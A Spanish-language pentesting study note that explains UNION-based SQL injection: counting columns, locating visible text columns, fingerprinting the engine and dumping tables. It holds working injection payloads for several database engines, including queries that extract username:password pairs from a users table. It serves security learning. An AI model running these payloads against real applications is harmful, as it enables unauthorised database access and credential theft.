---
tags:
  - Web/Red-Team
  - SQLi
  - Pentesting/Explotacion
Descripción: "Los tres pasos de la inyección UNION: contar columnas, localizar las visibles en la respuesta y dirigir ahí la extracción"
Fecha de actualización: 2026-12-10
Nota previa: "[[04 - La cláusula UNION]]"
Nota siguiente: "[[06 - Enumeración de la base de datos]]"
Area: "[[SQL Injection.base|SQL Injection]]"
---
Con la [[04 - La cláusula UNION|mecánica de UNION]] clara, la inyección práctica sigue tres pasos: averiguar **cuántas columnas** devuelve la consulta, identificar **cuáles son visibles** en la respuesta, y **dirigir ahí la extracción**. El escenario ideal es un parámetro cuyo resultado se imprime en la página —un buscador, un listado— donde una comilla provoca un error, confirmando la inyección según la [[01 - Detección de SQL Injection|metodología de detección]].

# Paso 1 · Detectar el número de columnas

`UNION` exige que ambos `SELECT` tengan el mismo número de columnas, así que <mark style="background: #FFB86CA6;">primero hay que contarlas</mark>. Dos métodos, y conviene conocer ambos porque cada uno falla donde el otro funciona.

## Método `ORDER BY`

Se ordena por número de columna, incrementando hasta que el motor falla porque la columna no existe:

```sql
' ORDER BY 1-- -
' ORDER BY 2-- -
' ORDER BY 3-- -
' ORDER BY 4-- -   -- OK
' ORDER BY 5-- -   -- ERROR: Unknown column '5' in 'order clause'
```

<mark style="background: #ADCCFFA6;">El último número que funciona es el total de columnas</mark>. Si falla en `5`, la tabla tiene 4. Este método **devuelve resultados hasta que aparece el error**, así que basta con observar cuándo se rompe la página.

Es búsqueda lineal; con muchas columnas, hacerlo por **bisección** ahorra peticiones: prueba `ORDER BY 16`, si falla `ORDER BY 8`, etc. Con 5 peticiones cubres hasta 32 columnas.

## Método `UNION SELECT NULL`

Se inyecta un `UNION` con un número creciente de `NULL` hasta que la consulta deja de fallar:

```sql
cn' UNION SELECT NULL,NULL,NULL-- -        -- ERROR: different number of columns
cn' UNION SELECT NULL,NULL,NULL,NULL-- -   -- OK: 4 columnas
```

A la inversa del anterior: **da error hasta que aciertas**.

| Situación | Método a usar |
| - | - |
| Caso general, poca huella | `ORDER BY` (no introduce datos nuevos) |
| `ORDER BY` filtrado por el WAF | `UNION SELECT NULL` |
| La inyección **está** en un `ORDER BY` | Ninguno: ver [[00 - Inyección en identificadores y cláusulas no parametrizables]] |
| La app envuelve la query (`SELECT * FROM (tu_query) x`) | `UNION SELECT NULL`; el `ORDER BY` se aplica al envoltorio |
| Motor estricto de tipos (MSSQL, PostgreSQL) | `UNION SELECT NULL`, nunca números |

<mark style="background: #FF5582A6;">Rellenar con números en MSSQL o PostgreSQL produce un error de conversión que se confunde con un error de conteo</mark>, y te hace creer que el número de columnas es otro. Con `NULL` ese ruido desaparece.

# Paso 2 · Localizar las columnas visibles y su tipo

Una consulta puede devolver varias columnas pero la aplicación imprimir solo algunas. <mark style="background: #FF5582A6;">Si colocamos el payload en una columna que no se muestra, no veremos su salida</mark>. Por eso, tras conocer el número de columnas, se inyecta con marcadores para ver cuáles se reflejan:

```sql
cn' UNION SELECT 1,2,3,4-- -
```

Si en la página aparecen `2`, `3` y `4` pero no `1`, esas tres posiciones son visibles y la `1` no (típico de un campo `id` que la app usa internamente pero no muestra). La regla de oro: **no pongas el payload en una columna no visible** (frecuentemente la primera).

En motores estrictos hay que resolver **dos** preguntas a la vez —qué posición se ve y qué posición acepta texto— y se hace con un barrido posición por posición:

```sql
' UNION SELECT 'inj',NULL,NULL,NULL-- -   -- ¿error de tipo? ¿aparece "inj"?
' UNION SELECT NULL,'inj',NULL,NULL-- -
' UNION SELECT NULL,NULL,'inj',NULL-- -
' UNION SELECT NULL,NULL,NULL,'inj'-- -
```

<mark style="background: #8000E1A6;">Cada petición responde dos cosas de golpe</mark>: si da error de conversión, esa columna es numérica o de fecha; si no da error y la cadena `inj` aparece en el HTML, esa es tu posición de salida. Usa un marcador improbable (`inj`, `zqx`), nunca `1` o `test`, para poder buscarlo con confianza en la respuesta.

> [!warning]+
> Una posición puede ser **visible pero inútil**: la app la pasa por `intval()`, por un formateador de fecha o por `htmlspecialchars` con *strip*. Si el marcador sale como `0` o vacío, prueba la siguiente posición antes de concluir que el payload falla.

# Paso 3 · Confirmar extracción real

Localizada una columna visible y textual, se prueba que podemos sacar datos reales colocando una función del motor en su lugar. `@@version` (o `VERSION()`) es el test estándar y además hace `fingerprinting`:

```sql
cn' UNION SELECT 1,@@version,3,4-- -
```

```text
| 10.3.22-MariaDB-1ubuntu1 | 3 | 4 |
```

<mark style="background: #FFB86CA6;">La respuesta no solo confirma la extracción: revela el motor y versión exactos</mark> (aquí MariaDB 10.3.22), lo que decide la sintaxis de toda la enumeración posterior.

# Cuando solo hay **una** columna visible

Es el caso más común en aplicaciones reales (un `<h1>` con el nombre del producto, por ejemplo), y donde la mayoría de los tutoriales se quedan cortos. No hace falta más de una: se **concatenan** todos los campos en esa única posición, con un separador que se distinga a simple vista.

```sql
-- MySQL / MariaDB
' UNION SELECT CONCAT(username,0x3a,password) FROM users-- -
-- PostgreSQL, Oracle, SQLite
' UNION SELECT username||':'||password FROM users-- -
-- MSSQL
' UNION SELECT username+':'+password FROM users-- -
```

<mark style="background: #ADCCFFA6;">`0x3a` es el literal hexadecimal de `:`</mark>, y se usa en lugar del carácter porque la comilla que necesitaría `':'` suele estar filtrada o ya consumida por el contexto. El mismo truco vale para cualquier separador: `0x7c` es `|`, `0x2c` es `,`.

Elige un separador que **no aparezca en los datos**. Un `:` dentro de un hash bcrypt no existe, pero dentro de una URL sí: si vas a extraer campos libres, usa algo como `0x3a3a3a` (`:::`).

# Cuando solo se imprime **una fila**

Si la plantilla renderiza un único registro, el `UNION` devuelve tus N filas pero solo ves la primera. Dos salidas:

1. **Recorrerlas con `LIMIT`/`OFFSET`**, una petición por fila:
   ```sql
   ' UNION SELECT CONCAT(username,0x3a,password) FROM users LIMIT 1 OFFSET 0-- -
   ' UNION SELECT CONCAT(username,0x3a,password) FROM users LIMIT 1 OFFSET 1-- -
   ```
   Equivalentes: `LIMIT 1,1` en MySQL, `OFFSET 1 ROWS FETCH NEXT 1 ROWS ONLY` en MSSQL 2012+, `ROWNUM` en Oracle antiguo.

2. **Agregarlas todas en un valor**, una sola petición — la opción correcta cuando el alcance incluye no hacer ruido:
   ```sql
   -- MySQL: ojo, group_concat_max_len por defecto son 1024 bytes
   ' UNION SELECT GROUP_CONCAT(username,0x3a,password SEPARATOR 0x0a) FROM users-- -
   ```

> [!warning]+
> <mark style="background: #FF5582A6;">`GROUP_CONCAT` trunca en silencio</mark>: la variable `group_concat_max_len` vale **1024 bytes** por defecto en MySQL y MariaDB, y el resultado se corta sin error ni aviso. Si la lista parece acabar a media palabra, no has llegado al final de la tabla. Súbela en la misma sesión con `SET SESSION group_concat_max_len = 1000000` si tienes `stacked queries`, o pagina con `LIMIT`/`OFFSET`. El equivalente en PostgreSQL (`string_agg`) y MSSQL 2017+ (`STRING_AGG`) no tiene ese límite.

# Checklist de la cadena completa

```text
1. Confirmar inyección        '  →  error ; ''  →  normal
2. Contar columnas            ' ORDER BY N-- -        (bisección)
3. Tipar y ubicar salida      ' UNION SELECT NULL,'inj',NULL-- -
4. Fingerprint                ' UNION SELECT NULL,@@version,NULL-- -
5. Aislar tus filas           ' AND 1=2 UNION SELECT ...
6. Enumerar esquema           information_schema      → nota 06
7. Volcar                     CONCAT / GROUP_CONCAT + LIMIT/OFFSET
```

> [!warning]+
> En 2026, una `UNION` injection con salida directa es cada vez más rara: los WAF detectan la palabra `UNION SELECT` con firmas básicas, y muchas apps ocultan errores. Cuando el conteo por `ORDER BY` funciona pero la salida no se refleja, probablemente estás ante una inyección **a ciegas** (boolean o time-based) y debes cambiar de enfoque hacia [[01 - Introducción a Blind SQL Injection|Blind SQLi]]. Si el `UNION SELECT` se bloquea pero la inyección existe, toca [[02 - Evasión de filtros y WAF a fondo|evadir el filtro]].

Con la posición de inyección fijada y el motor identificado, el siguiente paso es mapear y volcar el contenido de la base de datos: [[06 - Enumeración de la base de datos]].

> [!info]+ Fuentes
> - [PortSwigger — Determining the number of columns](https://portswigger.net/web-security/sql-injection/union-attacks) (ambos métodos de conteo y el sondeo de tipos con `NULL`)
> - [MySQL 8.4 — `group_concat_max_len`](https://dev.mysql.com/doc/refman/8.4/en/server-system-variables.html#sysvar_group_concat_max_len) (valor por defecto de 1024 y truncado silencioso)
> - [MySQL 8.4 — `LIMIT` syntax](https://dev.mysql.com/doc/refman/8.4/en/select.html) · [MSSQL — `OFFSET FETCH`](https://learn.microsoft.com/en-us/sql/t-sql/queries/select-order-by-clause-transact-sql)
